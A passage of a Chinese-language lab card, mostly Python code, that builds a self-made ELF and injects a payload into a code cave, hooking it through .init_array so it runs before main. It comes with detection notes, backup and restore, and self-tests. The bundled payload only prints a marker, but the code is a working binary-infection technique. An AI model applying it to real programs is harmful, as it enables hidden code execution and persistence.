                "[LAB] ctor prio=200 before main",
                "[LAB] main entered"]
    # 逐项定位标记行并要求下标严格递增，以此验证 DT_INIT_ARRAY 的升序执行顺序。
    positions = [lines.index(mark) for mark in expected if mark in lines]
    if len(positions) != len(expected) or positions != sorted(set(positions)):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "constructor order assertion failed")
    emit_log("INFO", "ctor.order.ok", EXIT_OK,
             "prio=100 -> prio=200 -> main order verified")
    return lines
```
条件：见卡头前提；`--pie` 会覆盖重建 `<VICTIM_ELF>`，须先确认该文件是自备靶场二进制；内嵌模板要求 x86_64 Linux gcc 支持 `__attribute__((constructor(priority)))` 与 `INSERT AFTER` 链接脚本语法。
检测/噪声：构建阶段产生 `gcc`/`ld` 子进程与 `<VICTIM_ELF>` 文件写入，可能被 auditd 的 `execve`/路径 watch 与 AIDE 基线记录；运行基线产生一次 `execve` 与 stdout 固定标记，无网络行为。

### 4. ELF 解析与节区/动态标签一致性检查

本段用 pyelftools 读取 ELF64 的节头、程序头与 `.dynamic` 标签，形成 `ElfInfo` 内存视图；`vaddr_to_offset` 完成虚拟地址到文件偏移的换算；`check_consistency` 强制校验 `DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ` 与 `.init_array` 的对应关系、8 字节对齐、`PT_LOAD` 覆盖、`.lab_initslots` 紧邻关系以及 `PT_GNU_RELRO` 覆盖风险，是后续修补的安全闸门。

```python
# elf_ctor_lab.py 第 4/9 段：ELF 解析与节区/动态标签一致性检查
@dataclasses.dataclass
class ElfInfo:
    """ELF64 只读视图：节头映射、动态标签、PT_LOAD/PT_GNU_RELRO 与符号表偏移。"""
    path: str
    e_type: str
    sect: dict[str, dict[str, int]] = dataclasses.field(default_factory=dict)
    dyn: dict[int, int] = dataclasses.field(default_factory=dict)
    loads: list[dict[str, int]] = dataclasses.field(default_factory=list)
    relro: list[dict[str, int]] = dataclasses.field(default_factory=list)
    symbols: dict[str, int] = dataclasses.field(default_factory=dict)


def inspect_elf(path: str | Path, with_symbols: bool = False) -> ElfInfo:
    """解析 ELF64 节头/程序头/动态标签；可选读取 .o 符号相对节偏移；异常归 E_VERIFY。"""
    if ELFFile is None:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "pyelftools 0.29+ is required")
    info = ElfInfo(path=str(path), e_type="")
    try:
        with open(path, "rb") as fh:
            elf = ELFFile(fh)
            info.e_type = elf.header["e_type"]
            for sec in elf.iter_sections():
                info.sect[sec.name] = {
                    "index": getattr(sec, "sh_index", -1),
                    "offset": sec["sh_offset"], "addr": sec["sh_addr"],
                    "size": sec["sh_size"], "flags": sec["sh_flags"],
                    "type": sec["sh_type"],
                }
            for seg in elf.iter_segments():
                p_type = seg["p_type"]
                if p_type == "PT_LOAD":
                    info.loads.append({
                        "offset": seg["p_offset"], "vaddr": seg["p_vaddr"],
                        "filesz": seg["p_filesz"], "memsz": seg["p_memsz"],
                        "flags": seg["p_flags"],
                    })
                elif p_type == "PT_GNU_RELRO" or p_type == PT_GNU_RELRO:
                    info.relro.append({"vaddr": seg["p_vaddr"], "memsz": seg["p_memsz"]})
            dynamic = elf.get_section_by_name(".dynamic")
            if dynamic is not None:
                for tag in dynamic.iter_tags():
                    raw_tag = tag.entry.d_tag
                    num = DT_TAG_NAMES.get(raw_tag, raw_tag)
                    if isinstance(num, int) and num in (DT_INIT, DT_INIT_ARRAY, DT_INIT_ARRAYSZ):
                        info.dyn[num] = tag.entry.d_val
            if with_symbols:
                for sec in elf.iter_sections():
                    if sec.name in (".symtab", ".dynsym"):
                        for sym in sec.iter_symbols():
                            if sym.name:
                                info.symbols[sym.name] = sym["st_value"]
    except (OSError, KeyError, ValueError) as exc:
        raise CardError(EXIT_VERIFY, "E_VERIFY",
                        f"ELF parse failed: {type(exc).__name__}") from exc
    emit_log("INFO", "elf.inspected", EXIT_OK,
             f"init_array consistent view: type={info.e_type} dyn_keys={len(info.dyn)}")
    return info


def vaddr_to_offset(info: ElfInfo, vaddr: int, size: int = 1) -> int:
    """把链接期虚拟地址换算为文件偏移；越出任何文件-backed PT_LOAD 报 E_VERIFY。"""
    for seg in info.loads:
        if seg["vaddr"] <= vaddr and vaddr + size <= seg["vaddr"] + seg["filesz"]:
            return seg["offset"] + (vaddr - seg["vaddr"])
    raise CardError(EXIT_VERIFY, "E_VERIFY", "vaddr outside file-backed PT_LOAD")


def check_consistency(info: ElfInfo, need_slots: bool = True) -> dict[str, Any]:
    """核对 .init_array 与 DT_INIT_ARRAY/DT_INIT_ARRAYSZ 一致性，返回可迁移结构摘要。"""
    for name in (".init_array", ".text"):
        if name not in info.sect:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"missing required section {name}")
    if DT_INIT_ARRAY not in info.dyn or DT_INIT_ARRAYSZ not in info.dyn:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "missing DT_INIT_ARRAY or DT_INIT_ARRAYSZ")
    ia, sz = info.sect[".init_array"], info.dyn[DT_INIT_ARRAYSZ]
    if info.dyn[DT_INIT_ARRAY] != ia["addr"]:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "DT_INIT_ARRAY mismatch with .init_array sh_addr")
    if sz != ia["size"]:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "DT_INIT_ARRAYSZ mismatch with .init_array sh_size")
    if sz == 0 or sz % SLOT_SIZE != 0:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "DT_INIT_ARRAYSZ must be positive multiple of 8")
    vaddr_to_offset(info, ia["addr"], sz)
    slots = sz // SLOT_SIZE
    if need_slots:
        tail = info.sect.get(".lab_initslots")
        if tail is None or tail["size"] < SLOT_SIZE:
            raise CardError(EXIT_VERIFY, "E_VERIFY", "no free .lab_initslots slot for append")
        if tail["addr"] != ia["addr"] + ia["size"]:
            raise CardError(EXIT_VERIFY, "E_VERIFY", ".lab_initslots not adjacent to .init_array")
    relro_hit = any(r["vaddr"] <= ia["addr"] < r["vaddr"] + r["memsz"] for r in info.relro)
    if relro_hit:
        emit_log("WARN", "branch.checked", EXIT_OK,
                 "PT_GNU_RELRO covers .init_array: runtime writes blocked")
    return {"e_type": info.e_type, "slots": slots, "relro": int(relro_hit),
            "init_array_addr": ia["addr"], "init_array_size": ia["size"]}
```
条件：见卡头前提；`check_consistency(..., need_slots=False)` 用于仅检查替换模式或只读校验，追加模式要求 `.lab_initslots` 与 `.init_array` 紧邻。
检测/噪声：只读解析磁盘 ELF，不改动目标；`elf.inspected` 与 RELRO 覆盖 `WARN` 为本脚本自产日志，不是系统遥测。

### 5. 备份与自备 PIC 载荷对象构建

本段在修补前用 `shutil.copy2` 建立 `<ELF_BACKUP>` 并核对 SHA-256（拒绝覆盖既有备份）；随后编译自备 `payload_source` 或内嵌 `PAYLOAD_C` 为 `payload.o`，用 `ld -shared -nostdlib` 验证可链接、`objcopy -O binary -j .labpayload` 抽取无重定位字节，并用 `readelf -rW` 强制拒绝 `.labpayload` 中存在外部重定位。`find_cave` 在 `.text` 内定位连续全零代码洞并校验执行权限与 `<ENTRY_OFFSET>` 可用空间。

```python
# elf_ctor_lab.py 第 5/9 段：备份与自备 PIC 载荷对象构建
def backup_victim(cfg: Config) -> str:
    """修补前把 <VICTIM_ELF> 复制到 <ELF_BACKUP>；拒绝覆盖已有备份，返回原文件 SHA-256。"""
    victim = Path(cfg.victim_elf)
    backup = Path(cfg.elf_backup)
    if not victim.is_file():
        raise CardError(EXIT_ARG, "E_NOT_FOUND", "victim ELF not found")
    if backup.exists():
        raise CardError(EXIT_ARG, "E_ARG", "backup already exists; restore or choose another path")
    backup.parent.mkdir(parents=True, exist_ok=True)
    original_sha = sha256_file(victim)
    shutil.copy2(victim, backup)
    if sha256_file(backup) != original_sha:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "backup digest mismatch")
    emit_log("INFO", "backup.written", EXIT_OK,
             "backup created and digest verified", bytes=victim.stat().st_size)
    return original_sha


def build_payload(cfg: Config, work: Path) -> tuple[bytes, int, Path, Path]:
    """编译自备 PIC 载荷为 payload.o 并抽取 .labpayload 字节；返回 (字节, 函数偏移, .o, .bin)。"""
    if cfg.payload_source:
        src = Path(cfg.payload_source)
        if not src.is_file():
            raise CardError(EXIT_ARG, "E_NOT_FOUND", "payload source not found")
    else:
        src = work / "payload.c"
        src.write_text(PAYLOAD_C, encoding="utf-8")
    obj = work / "payload.o"
    blob_path = work / "payload.bin"
    check_so = work / "payload_check.so"
    # -fPIC 与 -fno-stack-protector 避免 GOT 与栈保护符号；.labpayload 节内引用应闭合。
    require_cmd_ok(["gcc", "-O2", "-fPIC", "-fno-stack-protector",
                    "-fno-asynchronous-unwind-tables", "-c", str(src), "-o", str(obj)],
                   "compile PIC payload")
    # ld -shared -nostdlib 仅校验 payload.o 不依赖外部符号，产物随后删除不入库。
    require_cmd_ok(["ld", "-shared", "-nostdlib", "-o", str(check_so), str(obj)],
                   "link-check PIC payload")
    require_cmd_ok(["objcopy", "-O", "binary", "-j", ".labpayload", str(obj), str(blob_path)],
                   "extract payload section")
    relocs = require_cmd_ok(["readelf", "-rW", str(obj)], "inspect payload relocations")
    # 若 .labpayload 出现重定位项，直接搬移字节会引用错误地址，必须拒绝修补。
    if ".labpayload" in relocs.stdout:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "unhandled relocation in .labpayload")
    pinfo = inspect_elf(obj, with_symbols=True)
    section = pinfo.sect.get(".labpayload")
    if section is None or "lab_payload_ctor" not in pinfo.symbols:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "lab_payload_ctor or .labpayload missing")
    ctor_off = pinfo.symbols["lab_payload_ctor"] - section["addr"]
    blob = blob_path.read_bytes()
    if ctor_off < 0 or ctor_off >= len(blob) or not blob:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "payload constructor offset out of blob")
    emit_log("INFO", "payload.built", EXIT_OK,
             "PIC payload validated: no external relocations", bytes=len(blob))
    return blob, ctor_off, obj, blob_path


def find_cave(info: ElfInfo, blob_len: int, entry_offset: int) -> dict[str, int]:
    """在可执行 .text 内定位长度足够的全零代码洞；空间不足或段不可执行报 E_VERIFY。"""
    text = info.sect.get(".text")
    if text is None or not (text["flags"] & SHF_EXECINSTR):
        raise CardError(EXIT_VERIFY, "E_VERIFY", ".text missing or not executable")
    seg = next((s for s in info.loads
                if s["vaddr"] <= text["addr"] < s["vaddr"] + s["filesz"]
                and s["flags"] & PF_X), None)
    if seg is None:
        raise CardError(EXIT_VERIFY, "E_VERIFY", ".text not inside PF_X PT_LOAD")
    with open(info.path, "rb") as fh:
        fh.seek(text["offset"])
        body = fh.read(text["size"])
    # 扫描最长连续零字节区间；内嵌 ctor.c 的 lab_cave 正好提供 4096 字节全零区。
    best_start, best_len, cur_start, cur_len = -1, 0, -1, 0
    for idx, byte in enumerate(body):
        if byte == 0:
            if cur_len == 0:
                cur_start = idx
            cur_len += 1
            if cur_len > best_len:
                best_start, best_len = cur_start, cur_len
        else:
            cur_len = 0
    need = entry_offset + blob_len
    if best_start < 0 or best_len < need:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "no code cave with enough free space")
    # 洞内起点换算为链接期虚拟地址；PIE 与 ET_EXEC 均共用此 VMA 语义。
    cave_vaddr = text["addr"] + best_start
    emit_log("INFO", "cave.found", EXIT_OK, "executable zero cave located", bytes=best_len)
    return {"cave_vaddr": cave_vaddr, "cave_size": best_len, "entry_offset": entry_offset}
```
条件：见卡头前提；`<PAYLOAD_SOURCE>` 须导出 `lab_payload_ctor` 且将其代码与数据放入 `.labpayload` 节、无外部重定位；`<ELF_BACKUP>` 已存在时拒绝覆盖，避免误丢原始基线。
检测/噪声：`gcc`/`ld`/`objcopy`/`readelf` 子进程与 `<ELF_BACKUP>` 文件写入可被 auditd、AIDE 与 EDR 进程树采集；`payload.built` 只记字节数，不记载荷内容或完整哈希。

### 6. ELF 修补：槽位替换与追加扩展

本段是变体 B 的写入核心：`patch_elf` 计算载荷函数的链接期 VMA、把 `.labpayload` 字节写入代码洞，再按 `replace`（覆写 `DT_INIT_ARRAY` 首槽）或 `append`（写入 `.lab_initslots` 首槽并同步扩展 `DT_INIT_ARRAYSZ` 与 `.init_array` `sh_size`、缩减 `.lab_initslots` 头）修改磁盘字节。写入前校验目标 VMA 位于可执行 `PT_LOAD` 内；写入采用同目录临时文件加 `os.replace` 原子替换并保留原权限位。

```python
# elf_ctor_lab.py 第 6/9 段：ELF 修补：槽位替换与追加扩展
def find_shdr_index(data: bytearray, shoff: int, shentsize: int,
                    sh_addr: int, sh_offset: int) -> int:
    """按 sh_addr/sh_offset 在节头表中定位节索引，避免依赖 pyelftools 版本属性。"""
    for idx in range(shoff // shentsize + 64):
        pos = shoff + idx * shentsize
        if pos + shentsize > len(data):
            raise CardError(EXIT_VERIFY, "E_VERIFY", "section header table truncated")
        addr = struct.unpack_from("<Q", data, pos + SHDR_ADDR_OFF)[0]
        off = struct.unpack_from("<Q", data, pos + SHDR_OFFSET_OFF)[0]
        if addr == sh_addr and off == sh_offset:
            return idx
    raise CardError(EXIT_VERIFY, "E_VERIFY", "target section header not found")


def patch_dynamic_u64(data: bytearray, info: ElfInfo, tag: int, new_val: int) -> None:
    """在 .dynamic 节中定位指定标签的 16 字节项并回写新值；命中数不为 1 则拒绝。"""
    dyn = info.sect.get(".dynamic")
    if dyn is None:
        raise CardError(EXIT_VERIFY, "E_VERIFY", ".dynamic section missing")
    needle = struct.pack("<q", tag)
    hits = [dyn["offset"] + i for i in range(0, dyn["size"] - 15, 16)
            if data[dyn["offset"] + i:dyn["offset"] + i + 8] == needle]
    if len(hits) != 1:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "expected exactly one dynamic tag entry")
    struct.pack_into("<Q", data, hits[0] + 8, new_val)


def patch_append_headers(data: bytearray, info: ElfInfo) -> None:
    """追加一槽：DT_INIT_ARRAYSZ 与 .init_array sh_size +8，.lab_initslots 起点 +8、大小 -8。"""
    ia, tail = info.sect[".init_array"], info.sect[".lab_initslots"]
    new_arraysz = info.dyn[DT_INIT_ARRAYSZ] + SLOT_SIZE
    patch_dynamic_u64(data, info, DT_INIT_ARRAYSZ, new_arraysz)
    shoff = struct.unpack_from("<Q", data, 0x28)[0]
    shentsize = struct.unpack_from("<H", data, 0x3A)[0]
    ia_idx = find_shdr_index(data, shoff, shentsize, ia["addr"], ia["offset"])
    tail_idx = find_shdr_index(data, shoff, shentsize, tail["addr"], tail["offset"])
    struct.pack_into("<Q", data, shoff + ia_idx * shentsize + SHDR_SIZE_OFF,
                     ia["size"] + SLOT_SIZE)
    struct.pack_into("<Q", data, shoff + tail_idx * shentsize + SHDR_ADDR_OFF,
                     tail["addr"] + SLOT_SIZE)
    struct.pack_into("<Q", data, shoff + tail_idx * shentsize + SHDR_OFFSET_OFF,
                     tail["offset"] + SLOT_SIZE)
    struct.pack_into("<Q", data, shoff + tail_idx * shentsize + SHDR_SIZE_OFF,
                     tail["size"] - SLOT_SIZE)


def patch_elf(cfg: Config, work: Path) -> dict[str, Any]:
    """把自备 PIC 载荷写入代码洞并替换/追加 .init_array 槽位；返回可迁移修补摘要。"""
    info = inspect_elf(cfg.victim_elf)
    summary = check_consistency(info, need_slots=(cfg.mode == "append"))
    blob, ctor_off, _, _ = build_payload(cfg, work)
    cave = find_cave(info, len(blob), cfg.entry_offset)
    payload_vma = cave["cave_vaddr"] + cfg.entry_offset + ctor_off
    # 关键防错：槽位必须填链接期 VMA，且落在可执行段 VMA 范围内（PIE 下不填文件偏移）。
    if not any(s["flags"] & PF_X and s["vaddr"] <= payload_vma < s["vaddr"] + s["filesz"]
               for s in info.loads):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "payload VMA outside executable PT_LOAD")
    data = bytearray(Path(cfg.victim_elf).read_bytes())
    blob_off = vaddr_to_offset(info, cave["cave_vaddr"]) + cfg.entry_offset
    data[blob_off:blob_off + len(blob)] = blob
    if cfg.mode == "replace":
        slot_off = vaddr_to_offset(info, info.dyn[DT_INIT_ARRAY], SLOT_SIZE)
        struct.pack_into("<Q", data, slot_off, payload_vma)
    else:
        tail = info.sect[".lab_initslots"]
        tail_off = vaddr_to_offset(info, tail["addr"], SLOT_SIZE)
        struct.pack_into("<Q", data, tail_off, payload_vma)
        patch_append_headers(data, info)
    victim = Path(cfg.victim_elf)
    mode = stat.S_IMODE(victim.stat().st_mode)
    tmp = victim.with_name(victim.name + ".cskf-tmp")
    # 原子替换：写同目录临时文件并保留原权限位，避免中途失败留下半修补 ELF。
    tmp.write_bytes(data)
    os.chmod(tmp, mode)
    os.replace(tmp, victim)
    summary.update({"mode": cfg.mode, "payload_vma": hex(payload_vma),
                    "payload_bytes": len(blob), "sha256": sha256_file(victim)[:8]})
    emit_log("INFO", "elf.patched", EXIT_OK,
             f"{cfg.mode} mode: payload VMA written to .init_array chain", bytes=SLOT_SIZE)
    return summary
```
条件：见卡头前提；`replace` 覆写首个构造器槽（原 prio=100 不再执行），`append` 需 `.lab_initslots` 与 `.init_array` 紧邻且至少 8 字节；`<VICTIM_ELF>` 所在目录须可写以创建临时文件。
检测/噪声：对自备 ELF 的原地写入触发 auditd 文件写入/属性变更、AIDE 哈希与节区差异；`elf.patched` 日志只记模式、槽位字节数与 SHA-256 前 8 位，不记完整字节或绝对路径。

### 7. readelf 校验、chmod +x 运行与差异统计

本段先用 `readelf -S -d -l` 独立复核 `.init_array` 与 `DT_INIT_ARRAY`/`DT_INIT_ARRAYSZ` 的十六进制数值是否一致，再 `chmod +x` 执行修补后的自备二进制，断言载荷标记出现在 `[LAB] main entered` 之前，并统计修补前后 SHA-256 与变更字节数。`readelf` 复核失败以 `E_VERIFY`（3）退出，运行崩溃或非 0 以 `E_INTERNAL`（2）退出。

```python
# elf_ctor_lab.py 第 7/9 段：readelf 校验、chmod +x 运行与差异统计
def verify_with_readelf(cfg: Config) -> dict[str, Any]:
    """以 readelf -S -d -l 独立复核节区与动态标签一致，返回可迁移校验值。"""
    proc = require_cmd_ok(["readelf", "-S", "-d", "-l", cfg.victim_elf],
                          "verify ELF sections and dynamic tags")
    text = proc.stdout
    ia = re.search(r"^\s*\[\s*\d+\]\s+\.init_array\s+\S+\s+([0-9a-fA-F]+)\s+"
                   r"([0-9a-fA-F]+)\s+([0-9a-fA-F]+)\s+", text, re.M)
    dt_addr = re.search(r"\(DT_INIT_ARRAY\)\s+(0x[0-9a-fA-F]+)", text)
    dt_size = re.search(r"\(DT_INIT_ARRAYSZ\)\s+(0x[0-9a-fA-F]+)", text)
    if not (ia and dt_addr and dt_size):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "readelf missing init_array entries")
    sh_addr, sh_off, sh_size = (int(ia.group(i), 16) for i in (1, 2, 3))
    dyn_addr, dyn_size = int(dt_addr.group(1), 16), int(dt_size.group(1), 16)
    if sh_addr != dyn_addr or sh_size != dyn_size or sh_size % SLOT_SIZE != 0:
        raise CardError(EXIT_VERIFY, "E_VERIFY",
                        "readelf section/dynamic mismatch or unaligned DT_INIT_ARRAYSZ")
    info = inspect_elf(cfg.victim_elf)
    vaddr_to_offset(info, sh_addr, sh_size)
    emit_log("INFO", "readelf.verified", EXIT_OK,
             f"readelf consistent: slots={dyn_size // SLOT_SIZE} relro={len(info.relro)}")
    return {"init_array_addr": hex(sh_addr), "init_array_off": hex(sh_off),
            "init_array_size": hex(sh_size), "slots": dyn_size // SLOT_SIZE,
            "relro": len(info.relro)}


def run_patched(cfg: Config) -> list[str]:
    """chmod +x 后运行修补产物；断言载荷标记先于 main 标记出现。"""
    os.chmod(cfg.victim_elf, 0o755)
    proc = require_cmd_ok([cfg.victim_elf], "run patched ELF")
    lines = [ln for ln in proc.stdout.splitlines() if ln.startswith("[LAB] ")]
    payload_line = "[LAB] .init_array payload constructor ran before main"
    main_line = "[LAB] main entered"
    if payload_line not in lines or main_line not in lines:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "payload or main marker missing")
    if lines.index(payload_line) >= lines.index(main_line):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "payload marker not before main")
    emit_log("INFO", "patched.exec.ok", EXIT_OK, "payload marker observed before main marker")
    return lines


def diff_observables(cfg: Config, old_sha: str) -> dict[str, Any]:
    """比较修补前后 SHA-256 与字节差异数，仅用于教学对照，不输出文件内容。"""
    backup = Path(cfg.elf_backup)
    new_sha = sha256_file(cfg.victim_elf)
    changed = 0
    if backup.is_file():
        a, b = backup.read_bytes(), Path(cfg.victim_elf).read_bytes()
        changed = sum(x != y for x, y in zip(a, b)) + abs(len(a) - len(b))
    return {"sha256_before": old_sha[:8], "sha256_after": new_sha[:8],
            "bytes_changed": changed, "digest_changed": old_sha != new_sha}
```
条件：见卡头前提；`run_patched` 要求 `<PAYLOAD_SOURCE>` 使用默认标记文本或读者自写等价标记，否则需相应调整断言；`diff_observables` 仅在 `<ELF_BACKUP>` 存在时统计变更字节数。
检测/噪声：`chmod +x` 与修补后 `execve` 分别产生属性变更与进程创建遥测；构造器在运行早期输出标记（无网络/文件写入时），若读者自备载荷改为访问文件或回环服务，则同步产生对应审计与连接记录。

### 8. 失败分支静态预检与只读自检

本段把清单行列出的失败分支转成不修改靶场文件的只读检查项：`require_deps` 校验 Python/pyelftools/gcc/binutils 版本；`preflight_branches` 逐项报告 `.init_array` 缺失、无空闲槽、代码洞空间不足、`DT_INIT_ARRAYSZ` 与实际不符、RELRO 只读覆盖、PIE VMA 越段与段不可执行；`run_selftest` 汇总结果并退出 0 或 3，全程不创建、不改写任何靶场文件。

```python
# elf_ctor_lab.py 第 8/9 段：失败分支静态预检与只读自检
def require_deps() -> None:
    """检查 Python 3.11+、pyelftools 与 gcc/ld/objcopy/readelf 可用性；不满足报 E_VERIFY。"""
    if sys.version_info < (3, 11):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "Python 3.11+ required")
    if ELFFile is None:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "pyelftools 0.29+ required")
    for tool, opt in (("gcc", "--version"), ("ld", "--version"),
                      ("objcopy", "--version"), ("readelf", "--version")):
        proc = run_cmd([tool, opt])
        if proc.returncode != 0:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"tool check failed: {tool}")
    emit_log("INFO", "tool.checked", EXIT_OK, "python/pyelftools/gcc/binutils available")


def preflight_branches(cfg: Config) -> list[tuple[str, bool, str]]:
    """只读枚举失败分支条件，返回 (分支名, 是否通过, 简短说明) 列表，不改任何文件。"""
    checks: list[tuple[str, bool, str]] = []
    victim = Path(cfg.victim_elf)
    if not victim.is_file():
        return [("baseline_exists", False, "victim ELF not built yet")]
    try:
        info = inspect_elf(cfg.victim_elf)
        summary = check_consistency(info, need_slots=False)
    except CardError as exc:
        return [("init_array_layout", False, exc.short)]
    ia = info.sect[".init_array"]
    checks.append(("init_array_present", True, f"slots={summary['slots']}"))
    checks.append(("init_arraysz_aligned", info.dyn[DT_INIT_ARRAYSZ] % SLOT_SIZE == 0, "8-byte multiple"))
    checks.append(("init_arraysz_in_segment", True, "within file-backed PT_LOAD"))
    checks.append(("init_arraysz_matches_section",
                   info.dyn[DT_INIT_ARRAYSZ] == ia["size"], "dynamic tag vs sh_size"))
    tail = info.sect.get(".lab_initslots")
    checks.append(("free_slot_available",
                   tail is not None and tail["size"] >= SLOT_SIZE
                   and tail["addr"] == ia["addr"] + ia["size"], "adjacent reserved slots"))
    checks.append(("relro_writable", summary["relro"] == 0,
                   "PT_GNU_RELRO absent or not covering .init_array"))
    text = info.sect[".text"]
    exec_seg = any(s["flags"] & PF_X and s["vaddr"] <= text["addr"] < s["vaddr"] + s["filesz"]
                   for s in info.loads)
    cave_vaddr = text["addr"] + cfg.entry_offset
    cave_in_exec = any(s["flags"] & PF_X and s["vaddr"] <= cave_vaddr < s["vaddr"] + s["filesz"]
                       for s in info.loads)
    checks.append(("cave_segment_executable", bool(text["flags"] & SHF_EXECINSTR) and exec_seg,
                   ".text SHF_EXECINSTR and PF_X"))
    checks.append(("entry_offset_in_exec_vma", cave_in_exec,
                   "link-time VMA inside executable PT_LOAD (PIE safe)"))
    checks.append(("entry_offset_in_cave_budget", cfg.entry_offset <= CAVE_SIZE - 16,
                   "leaves room for payload bytes in 4096-byte cave"))
    return checks


def run_selftest(cfg: Config) -> int:
    """只读自检：工具/配置/ELF 失败分支枚举；不写靶场文件，存在硬性失败时退出 3。"""
    require_deps()
    checks = preflight_branches(cfg)
    failed = [name for name, ok, _ in checks if not ok]
    for name, ok, note in checks:
        emit_log("INFO" if ok else "WARN", "branch.checked", EXIT_OK if ok else EXIT_VERIFY,
                 f"branch {name}: {'pass' if ok else 'fail'} ({note})")
    if failed:
        raise CardError(EXIT_VERIFY, "E_VERIFY",
                        f"selftest failed branches: {','.join(failed)}")
    print(f"selftest ok: action=selftest checks={len(checks)} writes=0")
    return EXIT_OK
```
条件：见卡头前提；`--selftest` 不创建临时目录、不编译、不修补，只检查工具、配置与现有 `<VICTIM_ELF>` 的只读结构；若尚未执行 `build-a`，`baseline_exists` 返回失败提示。
检测/噪声：只读 `stat`/`open(O_RDONLY)` 与 `gcc --version` 等查询，不产生文件写入；`branch.checked` 的每支结果只记分支名与简短说明，不含路径或载荷细节。

### 9. 备份还原、流程编排与 main

本段实现 `restore_from_backup`（用 `<ELF_BACKUP>` 还原并逐字节核对 SHA-256）、`run` 动作编排与 `main` 分层异常兜底。`patch` 路径按「重建或复用自备基线 → 备份 → 修补 → `readelf` 校验 → `chmod +x` 运行观察 → 差异统计」顺序执行，`finally` 清理临时源码与 `payload.o`/`payload.bin`，使仓库与靶场只保留自备二进制、备份与文本卡。

```python
# elf_ctor_lab.py 第 9/9 段：备份还原、流程编排与 main
def restore_from_backup(cfg: Config) -> str:
    """用 <ELF_BACKUP> 还原 <VICTIM_ELF> 并核对 SHA-256；备份缺失报 E_NOT_FOUND。"""
    backup = Path(cfg.elf_backup)
    victim = Path(cfg.victim_elf)
    if not backup.is_file():
        raise CardError(EXIT_ARG, "E_NOT_FOUND", "backup ELF not found")
    expected = sha256_file(backup)
    shutil.copy2(backup, victim)
    os.chmod(victim, 0o755)
    if sha256_file(victim) != expected:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "restore digest mismatch")
    emit_log("INFO", "restored", EXIT_OK, "victim restored from backup and digest verified")
    return expected[:8]


def run(cfg: Config) -> int:
    """按动作分发执行；受控错误抛 CardError，临时目录在 finally 中清理。"""
    emit_log("INFO", "config.loaded", EXIT_OK,
             f"config loaded: log_level={cfg.log_level} action={cfg.action}")
    require_deps()
    work = Path(tempfile.mkdtemp(prefix="cskf-elfctor-"))
    try:
        if cfg.action == "selftest":
            return run_selftest(cfg)
        if cfg.action == "build-a":
            build_variant_a(cfg, work)
            lines = run_variant_a(cfg)
            print(f"variant-a ok: lines={len(lines)} pie={int(cfg.pie)}")
            return EXIT_OK
        if cfg.action == "verify":
            data = verify_with_readelf(cfg)
            print(f"verify ok: slots={data['slots']} relro={data['relro']}")
            return EXIT_OK
        if cfg.action == "restore":
            digest = restore_from_backup(cfg)
            print(f"restore ok: sha256={digest}")
            return EXIT_OK
        # patch 分支：自备基线不存在时先构建并核对构造器顺序；随后备份再写盘。
        if not Path(cfg.victim_elf).is_file():
            build_variant_a(cfg, work)
            run_variant_a(cfg)
        old_sha = backup_victim(cfg)
        patched = patch_elf(cfg, work)
        verified = verify_with_readelf(cfg)
        lines = run_patched(cfg)
        diff = diff_observables(cfg, old_sha)
        print(f"patch ok: mode={patched['mode']} slots={verified['slots']} "
              f"stdout_lines={len(lines)} bytes_changed={diff['bytes_changed']} "
              f"sha256={patched['sha256']}")
        return EXIT_OK
    finally:
        shutil.rmtree(work, ignore_errors=True)


def main(argv: list[str]) -> int:
    """入口：解析参数、合并配置、执行动作；按 D02 退出码 0–4 统一收尾。"""
    try:
        args = parse_args(argv)
        cfg = resolve_config(args)
        return run(cfg)
    except CardError as exc:
        emit_log("ERROR", "fatal", exc.code, "aborted",
                 err=f"{exc.short}: {exc.detail}")
        print(f"failed [{exc.short}]: {exc.detail}", file=sys.stderr)
        return exc.code
    except Exception as exc:  # noqa: BLE001 - 兜底未预期异常，不输出异常文本中的本机路径
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted: unexpected exception",
                 err=f"E_INTERNAL: {type(exc).__name__}")
        print(f"failed [E_INTERNAL]: {type(exc).__name__}", file=sys.stderr)
        return EXIT_INTERNAL


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```
条件：见卡头前提；`patch` 在 `<VICTIM_ELF>` 不存在时自动先执行变体 A 构建，因此要求 `<VICTIM_ELF>` 路径位于可写的自备靶场目录；`restore` 要求 `<ELF_BACKUP>` 存在。
检测/噪声：成功路径产生 `backup.written`、`elf.patched`、`readelf.verified`、`patched.exec.ok` 与 `restored` 日志；`fatal` 日志只含短码与简短原因，不含载荷字节、完整哈希或绝对路径；临时 `.o`/`.bin`/`.c`/`.ld` 在 `finally` 中删除。

## 预期行为与失败分支

| 情况 | 预期行为或失败结果 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `build-a` 正常 | 生成自备 `<VICTIM_ELF>`，`stdout` 依次出现 `[LAB] ctor prio=100 before main`、`[LAB] ctor prio=200 before main`、`[LAB] main entered`；`readelf -S -d` 可见 `.init_array` 与 `DT_INIT_ARRAYSZ` 相等 | 0 | `E_OK`（`variant_a.built`/`ctor.order.ok`） |
| `patch --mode replace` | 备份后把载荷 VMA 写入 `DT_INIT_ARRAY` 首槽；运行输出载荷标记，原 prio=100 构造器被替换，`prio=200` 与 `main` 仍输出；`DT_INIT_ARRAYSZ` 不变 | 0 | `E_OK`（`elf.patched`/`patched.exec.ok`） |
